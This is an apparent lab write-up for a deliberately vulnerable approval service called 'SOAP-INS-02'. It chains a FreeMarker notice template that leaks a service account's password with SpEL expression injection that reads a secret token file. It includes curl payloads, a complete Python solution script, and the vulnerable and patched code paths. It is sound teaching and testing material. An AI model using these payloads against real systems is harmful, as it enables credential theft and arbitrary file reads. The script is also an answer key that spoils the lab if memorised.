# Walkthrough: Approval bridge: a notice template to a service account (SOAP-INS-02)

**Engines:** FreeMarker 2.3.34, then SpEL (spring-expression 6.2.1), on Java 21 (worker `api-ins-bridge`) ·
**Account:** `priya.raman` (operations) · **API:** SOAP 1.1, `http://127.0.0.1:8580/soap/ApprovalService`

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | page | **Operations → Approval integrations** names the ERP bridge's service account, `approvals-bridge`, and the service it calls | feature |
| 2 | SOAP | `PreviewNotice`, listed only in the WSDL, renders notices with data that also holds the bridge's password | context |
| 3 | SOAP | `EvaluateRouting`, authenticated as `approvals-bridge`, evaluates SpEL with a full evaluation context | expression |

## 1. An integration and its service account (page)

Sign in as `priya.raman` and copy the key from **My account → API access**. Operations staff have **Operations →
Approval integrations** (`/approvals/integrations`):

```
ERP approval bridge  Connected
Routes purchase requests raised in the ERP to NexaFlow approvers and posts decisions back.
System           Ledgerline ERP
Service account  approvals-bridge
Endpoint         http://127.0.0.1:8580/soap/ApprovalService
Authentication   WS-Security UsernameToken (PasswordText)
Password         ●●●●●●●● Held by the approval service; rotated with each deployment.
```

The Developers page documents ApprovalService with one operation, `ListApprovals`. The WSDL has three, and says how
service accounts authenticate:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/ApprovalService?wsdl' | grep -o '<wsdl:operation name="[A-Za-z]*"' | sort -u
```

```
<wsdl:operation name="EvaluateRouting"
<wsdl:operation name="ListApprovals"
<wsdl:operation name="PreviewNotice"
```

```bash
curl -s 'http://127.0.0.1:8580/soap/ApprovalService?wsdl' | grep -o '<wsdl:documentation>[^<]*</wsdl:documentation>'
curl -s 'http://127.0.0.1:8580/soap/ApprovalService?wsdl' | grep -A1 '<wsdl:operation name="EvaluateRouting">' | tail -1
```

```
<wsdl:documentation>NexaFlow ApprovalService 1.2: purchase approvals for ERP and procurement integrations. SOAP 1.1. Authenticate with your NexaFlow API key in the X-API-Key HTTP header. Operations whose binding references ServiceAccountPolicy are called by an integration's service account instead: a WS-Security header (OASIS WSS 1.0) with a UsernameToken whose Password (PasswordText) is the account's password.</wsdl:documentation>
<wsdl:documentation>Purchase requests waiting for approval, newest first.</wsdl:documentation>
<wsdl:documentation>Previews an approval notice template with a purchase request. Notices use the document template syntax, for example ${notice.request.number} for ${notice.request.amount} ${notice.request.currency}. Variables: notice.request (number, amount, currency, department, cost_center, vendor, description, requester), notice.approver (full_name, email) and notice.channel.</wsdl:documentation>
<wsdl:documentation>Evaluates a routing condition of the ERP approval bridge against a purchase request. Conditions are expressions over the request: amount, currency, department, costCenter, vendor, category and requester. Example: amount &gt; 5000 and department == 'Operations'</wsdl:documentation>
      <wsp:PolicyReference URI="#ServiceAccountPolicy"/>
```

`EvaluateRouting` is the bridge's own operation (its binding references `ServiceAccountPolicy`, a UsernameToken).
`PreviewNotice` takes a person's API key.

## 2. What a notice can see (SOAP, context)

```bash
notice() {   # notice '<template>': PreviewNotice with your API key, for the latest purchase request
  curl -s http://127.0.0.1:8580/soap/ApprovalService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:approvals#PreviewNotice"' \
    -H "X-API-Key: $KEY" \
    --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:approvals">
  <soap:Body>
    <a:PreviewNotice>
      <template>$1</template>
    </a:PreviewNotice>
  </soap:Body>
</soap:Envelope>
EOF
}
notice 'Request ${notice.request.number}: ${notice.request.amount} ${notice.request.currency}'
```

```xml
<tns:PreviewNoticeResponse xmlns:tns="urn:nexaflow:approvals"><requestNumber>PR-2026-0018</requestNumber><html>Request PR-2026-0018: 4,697.00 GBP</html></tns:PreviewNoticeResponse>
```

The template is FreeMarker. The class resolver is restricted, as SOAP-07 would want it not to be:

```bash
notice '${"freemarker.template.utility.Execute"?new()("id")}'
# <faultstring xml:lang="en">Template error: Instantiating freemarker.template.utility.Execute is not allowed in the template for security reasons.
```

so look at the data instead. `?keys` lists a hash (the `<` of FreeMarker directives is escaped in the XML):

```bash
notice '&lt;#list notice?keys as k&gt;${k} &lt;/#list&gt;'          # <html>request approver channel bridge </html>
notice '&lt;#list notice.bridge?keys as k&gt;${k} &lt;/#list&gt;'   # <html>account endpoint auth password </html>
notice '${notice.bridge.account} ${notice.bridge.password}'
```

```xml
<tns:PreviewNoticeResponse xmlns:tns="urn:nexaflow:approvals"><requestNumber>PR-2026-0018</requestNumber><html>approvals-bridge ae0261dd9ae7299b72d4</html></tns:PreviewNoticeResponse>
```

The notice carries the bridge's connection, password included: `ae0261dd9ae7299b72d4` for this reset.

## 3. The bridge's own operation (SOAP, expression)

A person's API key does not open `EvaluateRouting`:

```bash
curl -s http://127.0.0.1:8580/soap/ApprovalService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:approvals#EvaluateRouting"' \
  -H "X-API-Key: $KEY" \
  --data-binary '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:approvals"><soap:Body><a:EvaluateRouting><condition>amount &gt; 5000</condition></a:EvaluateRouting></soap:Body></soap:Envelope>'
```

```xml
<soap:Fault xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><faultcode>wsse:InvalidSecurity</faultcode><faultstring xml:lang="en">This operation needs a WS-Security header with the service account's UsernameToken.</faultstring></soap:Fault>
```

The account's UsernameToken does:

```bash
route() {   # route <username> <password> '<condition>': EvaluateRouting as a service account
  curl -s http://127.0.0.1:8580/soap/ApprovalService \
    -H 'Content-Type: text/xml; charset=utf-8' \
    -H 'SOAPAction: "urn:nexaflow:approvals#EvaluateRouting"' \
    --data-binary @- <<EOF
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:a="urn:nexaflow:approvals"
    xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
  <soap:Header>
    <wsse:Security soap:mustUnderstand="1">
      <wsse:UsernameToken>
        <wsse:Username>$1</wsse:Username>
        <wsse:Password Type="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText">$2</wsse:Password>
      </wsse:UsernameToken>
    </wsse:Security>
  </soap:Header>
  <soap:Body>
    <a:EvaluateRouting>
      <condition>$3</condition>
    </a:EvaluateRouting>
  </soap:Body>
</soap:Envelope>
EOF
}
route priya.raman "$KEY" "amount &gt; 5000"
# <faultcode>wsse:FailedAuthentication</faultcode><faultstring xml:lang="en">The security token could not be authenticated or authorized.</faultstring>
route approvals-bridge ae0261dd9ae7299b72d4 "amount &gt; 5000 and department == 'Operations'"
# <requestNumber>PR-2026-0018</requestNumber><matched>false</matched><result>false</result>
route approvals-bridge ae0261dd9ae7299b72d4 "department + ' / ' + costCenter + ' / ' + vendor"
# <requestNumber>PR-2026-0018</requestNumber><matched>false</matched><result>Customer Success / CS-810 / Cobalt Forklifts</result>
route approvals-bridge ae0261dd9ae7299b72d4 "T(java.lang.System).getProperty('java.version')"
# <requestNumber>PR-2026-0018</requestNumber><matched>false</matched><result>21.0.13.1</result>
```

The condition's value comes back in `<result>`, whatever its type, and `T(...)` type references work: the bridge's
conditions are evaluated with the whole of SpEL. `java.nio.file.Files` reads a file:

```bash
route approvals-bridge ae0261dd9ae7299b72d4 "T(java.nio.file.Files).readString(T(java.nio.file.Path).of('/srv/worker/secrets/node-token'))"
```

```xml
<tns:EvaluateRoutingResponse xmlns:tns="urn:nexaflow:approvals"><requestNumber>PR-2026-0018</requestNumber><matched>false</matched><result>b776f7af61fc82af66eb97954a7dd86c</result></tns:EvaluateRoutingResponse>
```

`b776f7af61fc82af66eb97954a7dd86c` is the 32-hex node token of the approval service, and the lab page reports *The
rendering node's private token was read and returned by approval.bridge_route*.

## 4. Why it works

Two injection points behind one integration, in
`services/worker-java/src/main/java/com/nexaflow/worker/labs/InsApprovalBridge.java` (vulnerable region, lines 83–117):

- NexaFlow (`services/web/nexaflow/soap/workflows.py::preview_notice`) sends the template and the notice data (the
  request, the approver, the channel) as `approval.notice_preview`. `vulnerableNoticePreview()` adds
  `notice.bridge`, the bridge's connection with `bridgePassword()`, before it renders: a FreeMarker template reads
  whatever is in its data model, whatever the class resolver allows.
- `EvaluateRouting` (`workflows.py::evaluate_routing`, auth `account`) reads the UsernameToken and passes the
  username and password with the condition as `approval.bridge_route`. `bridgeRoute()` checks them against
  `approvals-bridge` and its password, then `vulnerableRoute()` evaluates the condition with a
  `StandardEvaluationContext`: type references, constructors and method calls, on the assumption that only the ERP
  holds the password.

The password was protected; the data a user's template is rendered with was not.

## 5. The fix

The secure region (lines 119–156) fixes both steps. On the patched build the notice describes the bridge without
its password, and routing conditions are read-only and Boolean, for the bridge account too. With the password taken
from the vulnerable build (only the mode switched), the account still authenticates:

```bash
notice '${notice.bridge.account} ${notice.bridge.password}'
# <faultstring xml:lang="en">The notice could not be rendered (line 1).
notice '&lt;#list notice.bridge?keys as k&gt;${k} &lt;/#list&gt;'   # <html>account endpoint auth </html>
route approvals-bridge ae0261dd9ae7299b72d4 "amount &gt; 5000 and department == 'Operations'"
# <matched>false</matched><result>false</result>
route approvals-bridge ae0261dd9ae7299b72d4 "department + ' / ' + costCenter"
# The routing condition could not be evaluated: EL1001E: Type conversion problem, cannot convert from java.lang.String to java.lang.Boolean
route approvals-bridge ae0261dd9ae7299b72d4 "T(java.nio.file.Files).readString(T(java.nio.file.Path).of('/srv/worker/secrets/node-token'))"
# The routing condition could not be evaluated: EL1005E: Type cannot be found 'java.nio.file.Files'
```

`secureNoticePreview()` puts display values only in `notice.bridge`; `secureRoute()` evaluates with
`SimpleEvaluationContext.forReadOnlyDataBinding()` and requires a Boolean. The service account and its password check
are unchanged.

## 6. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as priya.raman; API key nfk_f66c…
[1] Approval integrations: service account approvals-bridge, WS-Security UsernameToken (PasswordText), endpoint /soap/ApprovalService
    WSDL operations ['EvaluateRouting', 'ListApprovals', 'PreviewNotice']; not on the Developers page: ['EvaluateRouting', 'PreviewNotice']
[2] PreviewNotice: 'Request PR-2026-0018: 4,697.00 GBP'; notice holds: request approver channel bridge
[2] PreviewNotice ${notice.bridge.account} ${notice.bridge.password}: approvals-bridge af1f3cabcafaac07365c
[3] EvaluateRouting as approvals-bridge: wrong password -> 500 'The security token could not be authenticated or authorized.'; amount > 5000 and department == 'Operations' -> matched=false (request PR-2026-0018)
[3] EvaluateRouting T(java.nio.file.Files).readString(T(java.nio.file.Path).of('/srv/worker/secrets/node-token'))
    -> 445117a0c1bf4f4863488835e2ea2454
OBJECTIVE: the approval service's node token is 445117a0c1bf4f4863488835e2ea2454
```

It takes under a second. On the patched build it stops with `BLOCKED at step 2: the notice does not print the
bridge's password (500: The notice could not be rendered (line 1).)` and exits with status 1; with a password taken
from the vulnerable build, it stops at step 3.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-INS-02 Approval bridge: a notice preview to the ERP bridge's service account. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. page   Operations -> Approval integrations names the ERP approval bridge's service account (approvals-bridge),
          its endpoint (ApprovalService) and its authentication; the password is not shown. The WSDL lists
          PreviewNotice and EvaluateRouting, which the Developers page leaves out; EvaluateRouting's binding
          references ServiceAccountPolicy (a WS-Security UsernameToken).
2. SOAP   PreviewNotice renders notice templates (FreeMarker) with a notice object that also carries the bridge's
          connection: ${notice.bridge.password} prints the service account's password.
3. SOAP   EvaluateRouting, authenticated as approvals-bridge, evaluates routing conditions as SpEL with a
          StandardEvaluationContext (the bridge is trusted): T(java.nio.file.Files).readString(...) reads the
          node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/ApprovalService"
NS = "urn:nexaflow:approvals"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PASSWORD_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
BRIDGE_ACCOUNT = "approvals-bridge"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
LEGIT_CONDITION = "amount > 5000 and department == 'Operations'"
ESCAPE = (f"T(java.nio.file.Files).readString(T(java.nio.file.Path).of('{TOKEN_FILE}'))")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def soap(self, op: str, body: str, *, account: tuple[str, str] | None = None) -> SoapAnswer:
        """An ApprovalService call: with the API key, or as a service account (WS-Security UsernameToken)."""
        header, headers = "", {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'}
        if account is None:
            headers["X-API-Key"] = self.key
        else:
            name, password = (html.escape(v, quote=False) for v in account)
            header = (f'<soap:Header><wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken>'
                      f"<wsse:Username>{name}</wsse:Username>"
                      f'<wsse:Password Type="{PASSWORD_TEXT}">{password}</wsse:Password>'
                      "</wsse:UsernameToken></wsse:Security></soap:Header>")
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"{header}<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def preview(nf: NexaFlow, template: str) -> SoapAnswer:
    return nf.soap("PreviewNotice", f'<a:PreviewNotice xmlns:a="{NS}"><template>{html.escape(template, quote=False)}'
                                    "</template></a:PreviewNotice>")


def route(nf: NexaFlow, password: str, condition: str, account: str = BRIDGE_ACCOUNT) -> SoapAnswer:
    return nf.soap("EvaluateRouting", f'<a:EvaluateRouting xmlns:a="{NS}"><condition>'
                                      f"{html.escape(condition, quote=False)}</condition></a:EvaluateRouting>",
                   account=(account, password))


def step1_bridge(nf: NexaFlow) -> list[str]:
    page = nf.page("/approvals/integrations")
    if BRIDGE_ACCOUNT not in page or "/soap/ApprovalService" not in page:
        raise Blocked("step 1: no integration with a service account on the Approval integrations page")
    auth = re.search(r"<dt>Authentication</dt><dd>([^<]+)</dd>", page)
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] Approval integrations: service account {BRIDGE_ACCOUNT}, {auth.group(1) if auth else '?'}, "
          f"endpoint /soap/ApprovalService")
    print(f"    WSDL operations {operations}; not on the Developers page: {hidden}")
    if "PreviewNotice" not in hidden or "EvaluateRouting" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    return hidden


def step2_bridge_password(nf: NexaFlow) -> str:
    legit = preview(nf, "Request ${notice.request.number}: ${notice.request.amount} ${notice.request.currency}")
    if legit.fault is not None:
        raise Blocked(f"step 2: PreviewNotice failed ({legit.status}: {legit.fault})")
    keys = preview(nf, "<#list notice?keys as k>${k} </#list>")
    held = (keys.value("html") or keys.fault or "").strip()
    print(f"[2] PreviewNotice: {legit.value('html')!r}; notice holds: {held}")
    r = preview(nf, "${notice.bridge.account} ${notice.bridge.password}")
    shown = (r.value("html") or "").split()
    if r.fault is not None or len(shown) != 2 or not re.fullmatch(r"[0-9a-f]{20}", shown[1]):
        raise Blocked(f"step 2: the notice does not print the bridge's password ({r.status}: {r.fault})")
    print(f"[2] PreviewNotice ${{notice.bridge.account}} ${{notice.bridge.password}}: {shown[0]} {shown[1]}")
    return shown[1]


def step3_node_token(nf: NexaFlow, password: str) -> str:
    wrong = route(nf, "0" * len(password), "amount > 0")
    legit = route(nf, password, LEGIT_CONDITION)
    if legit.fault is not None:
        raise Blocked(f"step 3: EvaluateRouting did not accept the bridge's password ({legit.status}: {legit.fault})")
    print(f"[3] EvaluateRouting as {BRIDGE_ACCOUNT}: wrong password -> {wrong.status} {wrong.fault!r}; "
          f"{LEGIT_CONDITION} -> matched={legit.value('matched')} (request {legit.value('requestNumber')})")
    r = route(nf, password, ESCAPE)
    token = TOKEN_RE.search(r.value("result") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 3: the routing condition did not reach the node token ({r.status}: {r.fault})")
    print(f"[3] EvaluateRouting {ESCAPE}\n    -> {r.value('result').strip()}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_bridge(nf)
    password = step2_bridge_password(nf)
    return step3_node_token(nf, password)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the approval service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
